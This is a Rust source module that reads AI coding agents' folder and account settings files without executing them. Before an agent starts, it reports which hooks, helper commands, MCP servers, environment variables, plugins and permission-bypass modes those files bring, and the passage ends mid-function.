//! What an agent's own folder's settings bring that runs as the account, read on its start's
//! path before its harness runs (ARMADA-HOST-21): its start's line
//! ([`olo_armada_proto::FolderBrings`]). The agent's folder and, for Copilot, its repository
//! root and inherited workspace MCP files; Codex's and Copilot's account settings too. Nothing is run or expanded, and
//! nothing is written. Each file is read whole only where it is a regular file of at most
//! [`FILE_MAX`], opened without blocking and checked once open (a FIFO or a device can't
//! hold a start), each folder opened from the one above it with no link followed. Copilot's
//! account configuration files may be links, as with Home Manager. What is
//! shown is cut and cleaned ([`program_word`], [`name_shown`], [`host_of`]); each entry read
//! goes whole into a hash ([`olo_armada_proto::FolderBrings::hash`]), and nothing else of it
//! is kept.

use olo_armada_proto::{Brought, BroughtKind as K, CliKind, FolderBrings, Unread, UnreadWhy, Whose};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::ffi::CString;
use std::io::Read;
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
use std::os::unix::ffi::OsStrExt;
use std::path::Path;

/// The most of a settings file that is read: one larger is "too large; not read".
pub const FILE_MAX: u64 = 256 * 1024;
/// The most plugin folders looked into (Antigravity's `.agents/plugins/*/`).
pub const PLUGIN_FOLDERS_MAX: usize = 20;
/// The most entries kept (and the most of a folder's files counted).
pub const ENTRIES_MAX: usize = 200;
/// How much of a program's first word, or a path, is shown.
const PROGRAM_MAX: usize = 60;
/// How much of a name (a server's, a plugin's, a variable's) is shown.
const NAME_MAX: usize = 40;

/// Environment variables that change where a harness signs in or sends its requests: said
/// apart from the rest.
const PROVIDER_ENV: &[&str] = &[
    "ANTHROPIC_BASE_URL",
    "ANTHROPIC_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "ANTHROPIC_CUSTOM_HEADERS",
    "ANTHROPIC_BEDROCK_BASE_URL",
    "ANTHROPIC_VERTEX_BASE_URL",
    "CLAUDE_CODE_USE_BEDROCK",
    "CLAUDE_CODE_USE_VERTEX",
    "CLAUDE_CODE_API_KEY_HELPER_TTL_MS",
    "OPENAI_BASE_URL",
    "OPENAI_API_KEY",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "NODE_EXTRA_CA_CERTS",
    "SSL_CERT_FILE",
];

/// Claude Code's settings that run a command of themselves, by their key (a status line's
/// and a file suggestion's are tables whose `command` runs).
const CLAUDE_HELPERS: &[&str] = &["apiKeyHelper", "awsAuthRefresh", "awsCredentialExport", "gcpAuthRefresh", "otelHeadersHelper"];
const CLAUDE_COMMAND_TABLES: &[&str] = &["statusLine", "subagentStatusLine", "fileSuggestion"];

/// What is read for one start.
pub struct Reading<'a> {
    pub cli: CliKind,
    /// The agent's own folder.
    pub cwd: &'a Path,
    /// The account's home.
    pub home: &'a Path,
    /// Codex's home for this agent (its `CODEX_HOME`, else the account's `~/.codex`).
    pub codex_home: &'a Path,
    /// Copilot's home for this agent (its `COPILOT_HOME`, else the account's `~/.copilot`).
    pub copilot_home: &'a Path,
    /// Whether the account's connectors are given it (`account_mcp`): off, its start holds
    /// folder and account MCP servers (Claude Code and Copilot) and every plugin (Codex) off.
    pub connectors: bool,
}

/// What `r`'s folder's settings (and Codex's, the account's) bring.
pub fn read(r: &Reading<'_>) -> FolderBrings {
    read_with_mcp(r).0
}

/// The same reading, and the exact names of MCP servers held off by its account switch.
pub fn read_with_mcp(r: &Reading<'_>) -> (FolderBrings, McpRead) {
    let mut reader = Reader::default();
    if let Some(cwd) = open_top(r.cwd) {
        match r.cli {
            CliKind::Claude => claude(&mut reader, &cwd, r.connectors),
            CliKind::Codex => codex_folder(&mut reader, &cwd, r.connectors),
            CliKind::Copilot => {
                copilot_folder(&mut reader, &cwd, "");
                copilot_workspace_mcp(&mut reader, r.cwd, r.connectors);
            }
            CliKind::Antigravity => antigravity(&mut reader, &cwd),
            CliKind::Pi | CliKind::Command => {}
        }
    } else if r.cli == CliKind::Copilot {
        reader.mcp_unavailable.push("workspace".into());
    }
    if r.cli == CliKind::Codex {
        let label = if r.codex_home == r.home.join(".codex") { "~/.codex".to_owned() } else { name_shown(&r.codex_home.to_string_lossy(), PROGRAM_MAX) };
        if let Some(home) = open_top(r.codex_home) {
            codex_account(&mut reader, &home, &label, r.connectors);
        }
    }
    if r.cli == CliKind::Copilot {
        let label = if r.copilot_home == r.home.join(".copilot") { "~/.copilot".to_owned() } else { "COPILOT_HOME".to_owned() };
        if let Some(home) = open_top(r.copilot_home) {
            copilot_account(&mut reader, &home, &label, r.connectors);
        } else if !matches!(std::fs::symlink_metadata(r.copilot_home), Err(e) if e.kind() == std::io::ErrorKind::NotFound) {
            reader.mcp_unavailable.push(label);
        }
    }
    if r.cli == CliKind::Copilot {
        reader.mcp_unavailable.extend(reader.copilot_plugins.iter().map(|name| format!("plugin {}", name_shown(name, NAME_MAX))));
    }
    reader.done()
}

#[derive(Default)]
pub struct McpRead {
    pub servers: Vec<String>,
    pub unavailable: Vec<String>,
}

#[derive(Default)]
struct Reader {
    out: FolderBrings,
    folder: Option<Sha256>,
    account: Option<Sha256>,
    disabled_mcp: Vec<String>,
    mcp_unavailable: Vec<String>,
    copilot_plugins: std::collections::BTreeSet<String>,
}

impl Reader {
    /// `item` kept (while there is room), and `whole` (the entry as read, values and all)
    /// put in its owner's hash, under its file and key.
    fn push(&mut self, item: Brought, key: &str, whole: &Value) {
        self.hash(item.whose, &item.file, key, whole);
        if self.out.items.len() < ENTRIES_MAX {
            self.out.items.push(item);
        }
    }

    fn push_raw(&mut self, item: Brought, key: &str, whole: &[u8]) {
        let hash = match item.whose {
            Whose::Folder => self.folder.get_or_insert_with(Sha256::new),
            Whose::Account => self.account.get_or_insert_with(Sha256::new),
        };
        hash.update(item.file.as_bytes());
        hash.update([0]);
        hash.update(key.as_bytes());
        hash.update([0]);
        hash.update(whole);
        hash.update([0]);
        if self.out.items.len() < ENTRIES_MAX {
            self.out.items.push(item);
        }
    }

    fn hash(&mut self, whose: Whose, file: &str, key: &str, whole: &Value) {
        let h = match whose {
            Whose::Folder => self.folder.get_or_insert_with(Sha256::new),
            Whose::Account => self.account.get_or_insert_with(Sha256::new),
        };
        h.update(file.as_bytes());
        h.update([0]);
        h.update(key.as_bytes());
        h.update([0]);
        h.update(canonical(whole).as_bytes());
        h.update([0]);
    }

    fn unread(&mut self, whose: Whose, file: String, why: UnreadWhy, line: Option<u32>) {
        if [".mcp.json", "/mcp.json", "/mcp-config.json", "/config.json", "/settings.json", "/settings.local.json", "/.github", "/.claude"].iter().any(|ending| file.ends_with(ending))
            || matches!(file.as_str(), ".github" | ".claude")
        {
            self.mcp_unavailable.push(file.clone());
        }
        self.hash(whose, &file, "unread", &Value::String(format!("{why:?} {line:?}")));
        // (The account's unread files aren't the folder's to say.)
        if whose == Whose::Folder && self.out.unread.len() < ENTRIES_MAX {
            self.out.unread.push(Unread { file, why, line });
        }
    }

    /// `name` of folder `dir` (labelled `label` for what is said) read whole as JSON: none
    /// where it isn't there; said as unread where it can't be read.
    fn json(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        let bytes = self.bytes(whose, dir, name, label)?;
        match serde_json::from_slice::<Value>(&bytes) {
            Ok(v) => Some(v),
            Err(e) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotJson, u32::try_from(e.line()).ok().filter(|l| *l > 0));
                None
            }
        }
    }

    fn jsonc(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        self.jsonc_with_links(whose, dir, name, label, false)
    }

    fn jsonc_with_links(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str, follow_links: bool) -> Option<Value> {
        let bytes = match read_at(dir, name, follow_links) {
            Ok(found) => found?,
            Err(why) => {
                self.unread(whose, label.to_owned(), why, None);
                return None;
            }
        };
        let text = match std::str::from_utf8(&bytes).ok().and_then(Self::strip_jsonc) {
            Some(text) => text,
            None => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotJson, None);
                return None;
            }
        };
        match serde_json::from_str::<Value>(&text) {
            Ok(v) => Some(v),
            Err(e) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotJson, u32::try_from(e.line()).ok().filter(|l| *l > 0));
                None
            }
        }
    }

    /// The same of TOML, as JSON.
    fn toml(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        let bytes = self.bytes(whose, dir, name, label)?;
        let text = String::from_utf8_lossy(&bytes);
        match text.parse::<toml::Table>() {
            Ok(table) => serde_json::to_value(table).ok(),
            Err(e) => {
                let line = e.span().map(|s| text[..s.start.min(text.len())].matches('\n').count() as u32 + 1);
                self.unread(whose, label.to_owned(), UnreadWhy::NotToml, line);
                None
            }
        }
    }

    /// Copilot's workspace MCP files allow JSONC comments and trailing commas. Replace them
    /// without shifting lines or changing the bytes inside strings, then let serde validate JSON.
    fn strip_jsonc(text: &str) -> Option<String> {
        let mut bytes = text.as_bytes().to_vec();
        let mut i = 0;
        let mut string = false;
        let mut escaped = false;
        while i < bytes.len() {
            if string {
                if escaped {
                    escaped = false;
                } else if bytes[i] == b'\\' {
                    escaped = true;
                } else if bytes[i] == b'"' {
                    string = false;
                }
                i += 1;
                continue;
            }
            if bytes[i] == b'"' {
                string = true;
                i += 1;
                continue;
            }
            if bytes[i] == b'/' && bytes.get(i + 1) == Some(&b'/') {
                bytes[i] = b' ';
                bytes[i + 1] = b' ';
                i += 2;
                while i < bytes.len() && bytes[i] != b'\n' {
                    bytes[i] = b' ';
                    i += 1;
                }
                continue;
            }
            if bytes[i] == b'/' && bytes.get(i + 1) == Some(&b'*') {
                bytes[i] = b' ';
                bytes[i + 1] = b' ';
                i += 2;
                let mut closed = false;
                while i + 1 < bytes.len() {
                    if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                        bytes[i] = b' ';
                        bytes[i + 1] = b' ';
                        i += 2;
                        closed = true;
                        break;
                    }
                    if bytes[i] != b'\n' {
                        bytes[i] = b' ';
                    }
                    i += 1;
                }
                if !closed {
                    return None;
                }
                continue;
            }
            i += 1;
        }
        if string {
            return None;
        }
        let mut in_string = false;
        let mut escaped = false;
        for i in 0..bytes.len() {
            if in_string {
                if escaped {
                    escaped = false;
                } else if bytes[i] == b'\\' {
                    escaped = true;
                } else if bytes[i] == b'"' {
                    in_string = false;
                }
                continue;
            }
            if bytes[i] == b'"' {
                in_string = true;
                continue;
            }
            if bytes[i] != b',' {
                continue;
            }
            let mut next = i + 1;
            while next < bytes.len() && bytes[next].is_ascii_whitespace() {
                next += 1;
            }
            if bytes.get(next).is_some_and(|byte| matches!(*byte, b']' | b'}')) {
                bytes[i] = b' ';
            }
        }
        String::from_utf8(bytes).ok()
    }

    fn bytes(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Vec<u8>> {
        match read_at(dir, name, false) {
            Ok(found) => found,
            Err(why) => {
                self.unread(whose, label.to_owned(), why, None);
                None
            }
        }
    }

    /// Folder `name` of `dir`, opened with no link followed: none where it isn't there;
    /// one that is a link or a file is said as unread.
    fn dir(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<OwnedFd> {
        match open_at(dir, name, libc::O_DIRECTORY) {
            Ok(fd) => Some(fd),
            Err(e) if e.raw_os_error() == Some(libc::ENOENT) => None,
            Err(_) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotAFile, None);
                None
            }
        }
    }

    fn done(mut self) -> (FolderBrings, McpRead) {
        let hex = |h: Option<Sha256>| h.map(|h| h.finalize().iter().map(|b| format!("{b:02x}")).collect::<String>()).unwrap_or_default();
        self.disabled_mcp.sort();
        self.disabled_mcp.dedup();
        self.mcp_unavailable.sort();
        self.mcp_unavailable.dedup();
        (FolderBrings { hash: hex(self.folder), account_hash: hex(self.account), ..self.out }, McpRead { servers: self.disabled_mcp, unavailable: self.mcp_unavailable })
    }
}

/// `value` as JSON with each object's keys in order: what is hashed, the same whatever order
/// a file had them in.
fn canonical(value: &Value) -> String {
    match value {
        Value::Object(map) => {
            let mut keys: Vec<&String> = map.keys().collect();
            keys.sort();
            let inner: Vec<String> = keys.iter().map(|k| format!("{}:{}", Value::String((*k).clone()), canonical(&map[*k]))).collect();
            format!("{{{}}}", inner.join(","))
        }
        Value::Array(items) => format!("[{}]", items.iter().map(canonical).collect::<Vec<_>>().join(",")),
        other => other.to_string(),
    }
}

/// The agent's folder (or Codex's home) itself, as it is named: a folder.
fn open_top(path: &Path) -> Option<OwnedFd> {
    let c = CString::new(path.as_os_str().as_bytes()).ok()?;
    // SAFETY: a path we own, as a C string; the descriptor returned is ours alone.
    let fd = unsafe { libc::open(c.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY | libc::O_CLOEXEC) };
    // SAFETY: a fresh descriptor, owned from here.
    (fd >= 0).then(|| unsafe { OwnedFd::from_raw_fd(fd) })
}

/// `name` in `dir`, opened with no link followed, without blocking, with `flags` besides.
fn open_at(dir: &OwnedFd, name: &str, flags: libc::c_int) -> std::io::Result<OwnedFd> {
    let c = CString::new(name).map_err(|_| std::io::Error::from_raw_os_error(libc::EINVAL))?;
    // SAFETY: a descriptor we hold and a name we own; the one returned is ours alone.
    let fd = unsafe { libc::openat(dir.as_raw_fd(), c.as_ptr(), libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC | flags) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    // SAFETY: a fresh descriptor, owned from here.
    Ok(unsafe { OwnedFd::from_raw_fd(fd) })
}

/// File `name` of `dir`, whole: none where it isn't there; why not where it can't be read (a
/// link (unless allowed), a FIFO, a device, a folder; one larger than [`FILE_MAX`]).
fn read_at(dir: &OwnedFd, name: &str, follow_links: bool) -> Result<Option<Vec<u8>>, UnreadWhy> {
    let fd = match open_at(dir, name, 0) {
        Ok(fd) => fd,
        Err(e) if e.raw_os_error() == Some(libc::ENOENT) => return Ok(None),
        Err(e) if e.raw_os_error() == Some(libc::ELOOP) && follow_links => {
            let c = CString::new(name).map_err(|_| UnreadWhy::Unreadable)?;
            // SAFETY: the directory descriptor and name are valid; the opened descriptor is owned below.
            let fd = unsafe { libc::openat(dir.as_raw_fd(), c.as_ptr(), libc::O_RDONLY | libc::O_NONBLOCK | libc::O_CLOEXEC) };
            if fd < 0 {
                return Err(UnreadWhy::Unreadable);
            }
            // SAFETY: openat returned a fresh descriptor.
            unsafe { OwnedFd::from_raw_fd(fd) }
        }
        Err(e) if e.raw_os_error() == Some(libc::ELOOP) => return Err(UnreadWhy::NotAFile),
        Err(_) => return Err(UnreadWhy::Unreadable),
    };
    let file = std::fs::File::from(fd);
    let meta = file.metadata().map_err(|_| UnreadWhy::Unreadable)?;
    if !meta.file_type().is_file() {
        return Err(UnreadWhy::NotAFile);
    }
    if meta.len() > FILE_MAX {
        return Err(UnreadWhy::TooLarge);
    }
    let mut bytes = Vec::with_capacity(meta.len() as usize);
    file.take(FILE_MAX + 1).read_to_end(&mut bytes).map_err(|_| UnreadWhy::Unreadable)?;
    if bytes.len() as u64 > FILE_MAX {
        return Err(UnreadWhy::TooLarge);
    }
    Ok(Some(bytes))
}

/// The names in folder `dir` (at most [`ENTRIES_MAX`] looked at), in order, of entries
/// `keep` takes by their type.
fn names_in(dir: &OwnedFd, keep: impl Fn(&std::fs::FileType) -> bool) -> Vec<String> {
    let Ok(entries) = std::fs::read_dir(format!("/proc/self/fd/{}", dir.as_raw_fd())) else { return Vec::new() };
    let mut names: Vec<String> = entries.take(ENTRIES_MAX).flatten().filter(|e| e.file_type().is_ok_and(|t| keep(&t))).map(|e| e.file_name().to_string_lossy().into_owned()).collect();
    names.sort();
    names
}

/// A command's program as it is shown: its first word after any leading assignments
/// (`TOKEN=… node x.js` is `node`), never the assignments; "a command" where that word isn't
/// a plain name or path (letters, digits, `. _ - / + @ ~`); cut.
pub fn program_word(command: &str) -> String {
    let assignment = |w: &str| w.split_once('=').is_some_and(|(name, _)| name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'));
    let first = command.split_whitespace().find(|w| !assignment(w));
    match first {
        Some(w) if w.chars().all(|c| c.is_ascii_alphanumeric() || "._-/+@~".contains(c)) => cut(w, PROGRAM_MAX),
        _ => "a command".to_owned(),
    }
}

/// A name as it is shown: letters, digits and `. _ - / + @ ~ :` alone (a space as `_`;
/// control and format characters, bidi and zero-width ones among them, backticks, brackets
/// and line ends gone), so it can't read as Olo Agent Armada's own words; cut. "?" where
/// nothing is left.
pub fn name_shown(name: &str, most: usize) -> String {
    let kept: String = name
        .chars()
        .filter_map(|c| match c {
            c if c.is_alphanumeric() && !is_format(c) => Some(c),
            '.' | '_' | '-' | '/' | '+' | '@' | '~' | ':' => Some(c),
            ' ' => Some('_'),
            _ => None,
        })
        .collect();
    if kept.is_empty() { "?".to_owned() } else { cut(&kept, most) }
}

/// Unicode's format characters (bidi controls, zero-width ones, tags): never shown.
fn is_format(c: char) -> bool {
    matches!(c,
        '\u{00AD}' | '\u{0600}'..='\u{0605}' | '\u{061C}' | '\u{06DD}' | '\u{070F}' | '\u{0890}'..='\u{0891}' | '\u{08E2}' | '\u{180E}'
        | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{206F}' | '\u{FEFF}' | '\u{FFF9}'..='\u{FFFB}'
        | '\u{110BD}' | '\u{110CD}' | '\u{13430}'..='\u{1343F}' | '\u{1BCA0}'..='\u{1BCA3}' | '\u{1D173}'..='\u{1D17A}' | '\u{E0001}' | '\u{E0020}'..='\u{E007F}')
}

/// A URL's host alone, as it is shown (never its path, query, user or port): "a URL" where
/// there is none that is plain.
pub fn host_of(url: &str) -> String {
    let rest = url.split_once("://").map_or(url, |(_, rest)| rest);
    let authority = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host = authority.rsplit_once('@').map_or(authority, |(_, host)| host);
    let host = if let Some(v6) = host.strip_prefix('[') { v6.split(']').next().map(|h| format!("[{h}]")).unwrap_or_default() } else { host.split(':').next().unwrap_or_default().to_owned() };
    let host = host.to_ascii_lowercase();
    if !host.is_empty() && host.chars().all(|c| c.is_ascii_alphanumeric() || ".-[]:".contains(c)) { cut(&host, NAME_MAX) } else { "a URL".to_owned() }
}

fn cut(text: &str, most: usize) -> String {
    if text.chars().count() <= most { text.to_owned() } else { format!("{}…", text.chars().take(most.saturating_sub(1)).collect::<String>()) }
}

/// A hooks table (`{"Event": [{"matcher": …, "hooks": [{"type": "command", "command": …}]}]}`,
/// Claude Code's and Codex's alike): each command's program, each URL's host.
fn hooks_of(r: &mut Reader, hooks: &Value, whose: Whose, file: &str) {
    let Some(events) = hooks.as_object() else { return };
    for (event, groups) in events {
        // (Codex's `hooks.state` is its record of trust, not a hook.)
        if event == "state" {
            continue;
        }
        for group in groups.as_array().into_iter().flatten() {
            for handler in group.get("hooks").and_then(Value::as_array).into_iter().flatten() {
                let key = format!("hooks.{event}");
                let event = name_shown(event, NAME_MAX);
                if let Some(command) = handler.get("command").and_then(Value::as_str) {
                    r.push(Brought { kind: K::Hook, whose, name: program_word(command), detail: event, file: file.to_owned(), count: 0, held_off: false }, &key, handler);
                } else if let Some(url) = handler.get("url").and_then(Value::as_str) {
                    r.push(Brought { kind: K::HookUrl, whose, name: host_of(url), detail: event, file: file.to_owned(), count: 0, held_off: false }, &key, handler);
                } else {
                    // (A hook that runs no program of its own, a prompt or an MCP tool: in
                    // the hash, not the line.)
                    r.hash(whose, file, &key, handler);
                }
            }
        }
    }
}

/// An MCP servers table (`{"name": {"command": …} | {"url": …}}`) as `kind`.
fn servers_of(r: &mut Reader, servers: &Value, kind: olo_armada_proto::BroughtKind, whose: Whose, file: &str, held_off: bool) {
    for (name, server) in servers.as_object().into_iter().flatten() {
        let detail = match (server.get("command").and_then(Value::as_str), server.get("url").or_else(|| server.get("httpUrl")).or_else(|| server.get("serverUrl")).and_then(Value::as_str)) {
            (Some(command), _) => program_word(command),
            (None, Some(url)) => host_of(url),
            (None, None) => String::new(),
        };
        if held_off {
            r.disabled_mcp.push(name.clone());
        }
        r.push(Brought { kind, whose, name: name_shown(name, NAME_MAX), detail, file: file.to_owned(), count: 0, held_off }, &format!("mcp.{name}"), server);
    }
}

/// Environment variables' names (`{"NAME": value}`): a provider's apart.
fn env_of(r: &mut Reader, env: &Value, whose: Whose, file: &str, key: &str) {
    for (name, value) in env.as_object().into_iter().flatten() {
        let kind = if PROVIDER_ENV.contains(&name.as_str()) { K::ProviderEnv } else { K::Env };
        r.push(Brought { kind, whose, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, &format!("{key}.{name}"), value);
    }
}

fn counted(r: &mut Reader, kind: olo_armada_proto::BroughtKind, list: Option<&Value>, file: &str, key: &str) {
    if let Some(list) = list.and_then(Value::as_array).filter(|l| !l.is_empty()) {
        let count = u32::try_from(list.len()).unwrap_or(u32::MAX);
        r.push(Brought { kind, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.to_owned(), count, held_off: false }, key, &Value::Array(list.clone()));
    }
}

/// Claude Code's: `.claude/settings.json` and `.claude/settings.local.json`, and `.mcp.json`.
fn claude(r: &mut Reader, cwd: &OwnedFd, connectors: bool) {
    if let Some(dir) = r.dir(Whose::Folder, cwd, ".claude", ".claude") {
        for name in ["settings.json", "settings.local.json"] {
            let file = format!(".claude/{name}");
            let Some(s) = r.json(Whose::Folder, &dir, name, &file) else { continue };
            if let Some(hooks) = s.get("hooks") {
                hooks_of(r, hooks, Whose::Folder, &file);
            }
            for key in CLAUDE_COMMAND_TABLES {
                if let Some(command) = s.get(*key).and_then(|t| t.get("command")).and_then(Value::as_str) {
                    r.push(Brought { kind: K::Helper, whose: Whose::Folder, name: program_word(command), detail: (*key).to_owned(), file: file.clone(), count: 0, held_off: false }, key, &s[*key]);
                }
            }
            for key in CLAUDE_HELPERS {
                if let Some(command) = s.get(*key).and_then(Value::as_str) {
                    r.push(Brought { kind: K::Helper, whose: Whose::Folder, name: program_word(command), detail: (*key).to_owned(), file: file.clone(), count: 0, held_off: false }, key, &s[*key]);
                }
            }
            if let Some(env) = s.get("env") {
                env_of(r, env, Whose::Folder, &file, "env");
            }
            for (name, on) in s.get("enabledPlugins").and_then(Value::as_object).into_iter().flatten() {
                if on.as_bool() != Some(false) {
                    r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &format!("enabledPlugins.{name}"), on);
                }
            }
            for (name, market) in s.get("extraKnownMarketplaces").and_then(Value::as_object).into_iter().flatten() {
                r.push(Brought { kind: K::Marketplace, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &format!("extraKnownMarketplaces.{name}"), market);
            }
            if s.get("disableAllHooks").and_then(Value::as_bool) == Some(true) {
                r.push(Brought { kind: K::HooksOff, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.clone(), count: 0, held_off: false }, "disableAllHooks", &Value::Bool(true));
            }
            let permissions = s.get("permissions");
            counted(r, K::Allow, permissions.and_then(|p| p.get("allow")), &file, "permissions.allow");
            counted(r, K::Directories, permissions.and_then(|p| p.get("additionalDirectories")).or_else(|| s.get("additionalDirectories")), &file, "additionalDirectories");
            if let Some(mode) = permissions.and_then(|p| p.get("defaultMode")).and_then(Value::as_str).filter(|m| *m == "bypassPermissions") {
                r.push(Brought { kind: K::Bypass, whose: Whose::Folder, name: mode.to_owned(), detail: String::new(), file: file.clone(), count: 0, held_off: false }, "permissions.defaultMode", &Value::String(mode.to_owned()));
            }
        }
    }
    if let Some(mcp) = r.json(Whose::Folder, cwd, ".mcp.json", ".mcp.json")
        && let Some(servers) = mcp.get("mcpServers")
    {
        servers_of(r, servers, K::McpNamed, Whose::Folder, ".mcp.json", !connectors);
    }
}

/// Codex's, in the agent's own folder: `.codex/config.toml`, `.codex/hooks.json` and
/// `.codex/rules/`.
fn codex_folder(r: &mut Reader, cwd: &OwnedFd, connectors: bool) {
    let Some(dir) = r.dir(Whose::Folder, cwd, ".codex", ".codex") else { return };
    let file = ".codex/config.toml";
    if let Some(c) = r.toml(Whose::Folder, &dir, "config.toml", file) {
        if let Some(servers) = c.get("mcp_servers") {
            servers_of(r, servers, K::McpServer, Whose::Folder, file, false);
        }
        if let Some(path) = c.get("model_instructions_file").and_then(Value::as_str) {
            r.push(
                Brought { kind: K::InstructionsFile, whose: Whose::Folder, name: name_shown(path, PROGRAM_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false },
                "model_instructions_file",
                &c["model_instructions_file"],
            );
        }
        if let Some(set) = c.get("shell_environment_policy").and_then(|p| p.get("set")) {
            env_of(r, set, Whose::Folder, file, "shell_environment_policy.set");
        }
        if let Some(hooks) = c.get("hooks") {
            hooks_of(r, hooks, Whose::Folder, file);
        }
        // (Whether it sets them, never what they say: C8.)
        if c.get("developer_instructions").and_then(Value::as_str).is_some_and(|d| !d.trim().is_empty()) {
            r.push(Brought { kind: K::Instructions, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, "developer_instructions", &c["developer_instructions"]);
        }
        plugins_of(r, &c, Whose::Folder, file, connectors);
    }
    if let Some(h) = r.json(Whose::Folder, &dir, "hooks.json", ".codex/hooks.json")
        && let Some(hooks) = h.get("hooks")
    {
        hooks_of(r, hooks, Whose::Folder, ".codex/hooks.json");
    }
    if let Some(rules) = r.dir(Whose::Folder, &dir, "rules", ".codex/rules") {
        let names = names_in(&rules, |t| t.is_file());
        if !names.is_empty() {
            let count = u32::try_from(names.len()).unwrap_or(u32::MAX);
            r.push(Brought { kind: K::Rules, whose: Whose::Folder, name: String::new(), detail: String::new(), file: ".codex/rules".into(), count, held_off: false }, "rules", &Value::Array(names.into_iter().map(Value::String).collect()));
        }
    }
}

/// Codex's plugins turned on in settings `c` (`[plugins."name@market"]`, not `enabled =
/// false`): held off where its start turns plugins off.
fn plugins_of(r: &mut Reader, c: &Value, whose: Whose, file: &str, connectors: bool) {
    for (name, plugin) in c.get("plugins").and_then(Value::as_object).into_iter().flatten() {
        if plugin.get("enabled").and_then(Value::as_bool) != Some(false) {
            r.push(Brought { kind: K::Plugin, whose, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: !connectors }, &format!("plugins.{name}"), plugin);
        }
    }
}

/// The account's own Codex hooks and plugins, in its home `home` (labelled `label`):
/// `config.toml` and `hooks.json`. Never written.
fn codex_account(r: &mut Reader, home: &OwnedFd, label: &str, connectors: bool) {
    let file = format!("{label}/config.toml");
    if let Some(c) = r.toml(Whose::Account, home, "config.toml", &file) {
        if let Some(hooks) = c.get("hooks") {
            hooks_of(r, hooks, Whose::Account, &file);
        }
        plugins_of(r, &c, Whose::Account, &file, connectors);
    }
    let file = format!("{label}/hooks.json");
    if let Some(h) = r.json(Whose::Account, home, "hooks.json", &file)
        && let Some(hooks) = h.get("hooks")
    {
        hooks_of(r, hooks, Whose::Account, &file);
    }
}

/// Copilot's workspace configuration and custom instructions.
fn copilot_folder(r: &mut Reader, cwd: &OwnedFd, prefix: &str) {
    let github_path = format!("{prefix}.github");
    let copilot_path = format!("{github_path}/copilot");
    let claude_path = format!("{prefix}.claude");
    let github = r.dir(Whose::Folder, cwd, ".github", &github_path);
    let copilot = github.as_ref().and_then(|dir| r.dir(Whose::Folder, dir, "copilot", &copilot_path));
    if let Some(dir) = &copilot {
        for name in ["settings.json", "settings.local.json"] {
            copilot_settings(r, dir, name, &format!("{copilot_path}/{name}"), Whose::Folder);
        }
    }
    if let Some(dir) = &github {
        copilot_hooks(r, dir, Whose::Folder, &format!("{github_path}/hooks"));
    }
    copilot_claude_settings(r, cwd, &claude_path);
    let instruction_prefix = prefix.trim_end_matches('/');
    copilot_instruction_file(r, cwd, Whose::Folder, instruction_prefix, "CLAUDE.md");
    copilot_instruction_file(r, cwd, Whose::Folder, instruction_prefix, "GEMINI.md");
    copilot_instruction_file(r, cwd, Whose::Folder, instruction_prefix, "AGENTS.md");
    if let Some(dir) = &github {
        copilot_instruction_file(r, dir, Whose::Folder, &github_path, "copilot-instructions.md");
        copilot_instruction_tree(r, dir, Whose::Folder, &format!("{github_path}/instructions"), "instructions", ".instructions.md", 0);
    }
    if let Some(dir) = r.dir(Whose::Folder, cwd, ".claude", &claude_path) {
        copilot_instruction_file(r, &dir, Whose::Folder, &claude_path, "CLAUDE.md");
        copilot_instruction_tree(r, &dir, Whose::Folder, &format!("{claude_path}/rules"), "rules", ".md", 0);
    }
}

/// Copilot's own files in `COPILOT_HOME`.
fn copilot_account(r: &mut Reader, home: &OwnedFd, label: &str, connectors: bool) {
    copilot_settings(r, home, "settings.json", &format!("{label}/settings.json"), Whose::Account);
    let mcp_file = format!("{label}/mcp-config.json");
    if let Some(mcp) = r.jsonc_with_links(Whose::Account, home, "mcp-config.json", &mcp_file, true)
        && let Some(servers) = mcp.get("mcpServers")
    {
        servers_of(r, servers, K::McpServer, Whose::Account, &mcp_file, !connectors);
    }
    copilot_hooks(r, home, Whose::Account, &format!("{label}/hooks"));
    copilot_installed_plugins(r, home, label, connectors);
    copilot_instruction_file(r, home, Whose::Account, label, "copilot-instructions.md");
    copilot_instruction_tree(r, home, Whose::Account, &format!("{label}/instructions"), "instructions", ".instructions.md", 0);
}

fn copilot_settings(r: &mut Reader, dir: &OwnedFd, name: &str, file: &str, whose: Whose) {
    let Some(settings) = r.jsonc_with_links(whose, dir, name, file, whose == Whose::Account) else { return };
    if let Some(hooks) = settings.get("hooks") {
